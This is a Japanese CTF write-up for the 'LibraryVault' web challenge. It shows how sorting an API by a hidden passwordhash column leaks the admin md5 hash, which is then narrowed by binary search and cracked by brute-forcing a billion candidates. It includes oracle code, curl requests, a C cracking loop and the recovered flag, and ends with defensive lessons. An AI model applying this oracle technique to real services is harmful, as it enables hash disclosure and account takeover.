---
title: "並べ替えの列でハッシュを当てる｜BSides Algiers 2k26 LibraryVault writeup"
slug: bsides-2k26-web-library-vault
date: 2026-12-19
kind: writeup
field: security
summary: "返す列は絞るが並べ替えの列は絞らない API の問題。passwordhash での並び順を手がかりに admin のハッシュを二分探索で絞り、10 億通りの総当たりと合わせてパスワードを割り出した記録。"
comment: "返す列は絞っても、並べ替えの列を絞ってないと並び順から漏れる。地味だけど実務でもありそうな穴。"
draft: true
status: "⏳ 2027/01/28 公開予定"
queue: 47
---

BSides Algiers 2k26 CTF の web の問題「LibraryVault」の writeup。値は返さなくても、その列で並べ替えられるだけで、並び順から中身が漏れる。

> The Head Librarian swears the vault is airtight

- 接続先: チームごとに立てるインスタンス（`https://<ランダム>-web-libraryvault.instances.bsides.shellmates.club/`、約 30 分で消える）
- 配布物: `LibraryVault.zip`（Flask + SQLite の図書館サイトのソース一式）
- タグ: web, oracle, sqlite
- フラグ: `shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}`

## 最初に見たもの

フラグは `/admin` に出る。`admin` でログインしていることが条件（`app/routes/admin.py`）。

`admin` のパスワードは `setup_db.py` で決まる。

```python
("admin", hashlib.md5(f"EMP-{secrets.randbelow(10**9):09d}".encode()).hexdigest()),
```

- 形は `EMP-` + 数字 9 桁。候補は 10^9（10 億）通り。
- 保存されるのは md5 のハッシュ（16 進 32 文字）。

ログインは 5 秒に 1 回までに絞られている（`app/routes/auth.py` の `allow(request.remote_addr, 5.0)`）。10 億通りを直接試すのは無理。

蔵書の一覧 API（`app/routes/api.py`）は、表の名前と並べ替えの列を受け取る。

```python
_IDENT = re.compile(r'^[a-zA-Z]+$')

table = request.args.get("table", "books")
sort  = request.args.get("sort",  "year")
if not _IDENT.match(table) or not _IDENT.match(sort): ...   # 英字だけ
if not table_exists(conn, table): ...                        # 実在する表だけ
if sort not in table_columns(conn, table): ...               # 実在する列だけ
```

`app/db.py` の中身:

```python
rows = conn.execute(
    f"SELECT * FROM {table} {clause} ORDER BY {sort} ASC", params
).fetchall()
cfg = conn.execute("SELECT exposecols FROM apimeta WHERE tablename=?", (table,)).fetchone()
if cfg:
    expose = set(cfg["exposecols"].split(","))
    return [{k: v for k, v in dict(r).items() if k in expose} for r in rows]
```

`apimeta` の設定で、`users` 表は `id,username` だけを返す。`passwordhash` は**返さない**。

## 穴

返す列は絞っているが、**並べ替えに使う列は絞っていない**。

`/api/catalog?table=users&sort=passwordhash` は通る。返るのは `id` と `username` だけだが、順番は `passwordhash` の小さい順。

登録は誰でもできる（`POST /api/register`）。自分で作ったユーザーのハッシュは自分で計算できる。だから、

- 自分のユーザーが `admin` より前に並ぶ → `admin` のハッシュは自分のより大きい
- 後ろに並ぶ → 小さい（か等しい）

と分かる。これを「オラクル」（はい / いいえだけを答えてくれる口）として使い、二分探索で `admin` のハッシュを絞る。文字を埋め込む類の SQL 注入ではない。入力の検査は正しく、漏れるのは並び順だけ。

## 解き方

1. 並べ替えが通ることを確かめる。

   ```
   $ curl "$B/api/catalog?table=users&sort=passwordhash"
   [{"id":1,"username":"admin"}]
   ```

2. **前半: 適当なパスワードで二分探索する。** いまの範囲 `[lo, hi)` の真ん中あたりにハッシュが落ちるパスワードを手元で探し、そのパスワードでユーザーを登録して、`admin` との前後を見る。

   - パスワードの条件は 8 文字以上・大文字と数字を含む（`app/policy.py`）。`Aa1x<番号>_<乱数>` の形にした。
   - 範囲が半分になるたび、真ん中に落ちるパスワードを探す手間は 2 倍になる。そこで 21 ビットぶん（約 20 回）で止めた。ここまでなら md5 の計算は合計で数百万回、数秒で済む。
   - 結果、`admin` のハッシュは `4f3f3afa…` 〜 `4f3f41ac…` の間と分かった。

3. **手元で 10 億通りを総当たりする。** `EMP-000000000` 〜 `EMP-999999999` の md5 を全部計算し、2 の範囲に入るものだけ残す（`brute.c`）。413 個に減った。

4. **後半: 候補そのもので二分探索する。** 候補の `EMP-…` はパスワードの条件（大文字・数字・8 文字以上）を満たすので、そのまま登録に使える。413 個をハッシュの順に並べ、真ん中の候補を登録して前後を見る。9 回ほどで 1 個に決まる。

   - 残ったのは `EMP-472847481`（md5 は `4f3f3f9e8669bc1fe1ea554f9f1d6929`）。
   - 候補が `admin` と同じハッシュのとき、並び順は「等しい」になる。このとき `admin` は自分より後ろには並ばなかった（`admin` のほうが先に登録された行なので前に来る）。念のため隣の候補も控えておいた。

5. `admin` / `EMP-472847481` でログインする。1 回で通り、`/admin` に転送された。ページの中の `flag-value` にフラグがある。

## スクリプトの要点と実行結果

使ったスクリプトと、保存したファイル:

- `p1.py` — 前半の二分探索（登録とオラクルの関数もここ）
- `brute.c` — 10 億通りの総当たり
- `p2.py` — 後半の二分探索
- `cands.txt` — 総当たりで残った 413 候補
- `admin.html` — 取得した `/admin` のページ

オラクル（`p1.py`）:

```python
def admin_gt(u):
    """admin のハッシュ > 自分のユーザーのハッシュ なら True"""
    l = [x['username'] for x in json.loads(curl(B + '/api/catalog?table=users&sort=passwordhash'))]
    return l.index('admin') > l.index(u)
```

前半の進み方（`p1.err` の末尾。左が下限、右が上限）:

```
4f3f21d8f0f4c70f454fdbdecb986bb3 4f3f41ac64d3fd37b48ee672ebb81f6e
4f3f303508edbeee3e28c43804ab23c6 4f3f41ac64d3fd37b48ee672ebb81f6e
4f3f3afa56b020aa58d342d624626d48 4f3f41ac64d3fd37b48ee672ebb81f6e
```

前半は 37 秒ほどで終わった。

総当たり（`brute.c`。macOS の CommonCrypto の `CC_MD5` を使い、4 プロセスに分ける）:

```c
for (long n = p; n < 1000000000L; n += N) {
    snprintf(buf, sizeof buf, "EMP-%09ld", n); CC_MD5(buf, 13, d);
    if (memcmp(d, lo, 16) >= 0 && memcmp(d, hi, 16) <= 0) { /* 候補として出力 */ }
}
```

```
$ cc -O2 -Wno-deprecated-declarations -o brute brute.c
$ ./brute 4f3f3afa56b020aa58d342d624626d48 4f3f41ac64d3fd37b48ee672ebb81f6e > cands.txt
（4 コアで約 1 分 2 秒）
$ wc -l cands.txt
     413 cands.txt
```

後半（`p2.py`）の出力は保存していない。

`admin.html` の該当行:

```html
<div class="flag-value">shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}</div>
```

## つまずいた点・学び

- 接続先が問題文になく、推測したホスト名は 404 だった。スコアボードからチーム用のインスタンスを立てる方式。
- 配布物の `flag.txt`（`shellmates{f4k3_fl4g_f0r_t3st1ng}`）は手元用の偽物。
- 「値を返さない」だけでは隠せていない。**並べ替え・絞り込みに使えるだけで、値は 1 ビットずつ漏れる。** 返す列の許可リストと同じものを、並べ替えの列にも当てる必要がある。
- ハッシュ 128 ビットを全部二分探索で求めるのは無理（狙った位置に落ちるパスワードを探す手間が、1 ビットごとに倍になる）。ここが効いたのは、**元のパスワードの候補が 10 億通りしかない**から。上位 20 ビットほど分かれば、候補は数百個まで減る。
- 後半で「候補そのものをパスワードとして登録する」と、狙った位置のハッシュを探す手間がなくなる。前半と後半で道具を替えるのが要点だった。
- ログインの回数制限（5 秒に 1 回）は、最後の 1 回しか使わないので効かなかった。制限をかける場所が、漏れる場所と違っていた。
- md5 は速すぎる。10 億回が普通のノート PC で 1 分。パスワードの保存には、わざと遅く作られた方式（bcrypt、argon2 など）を使う。
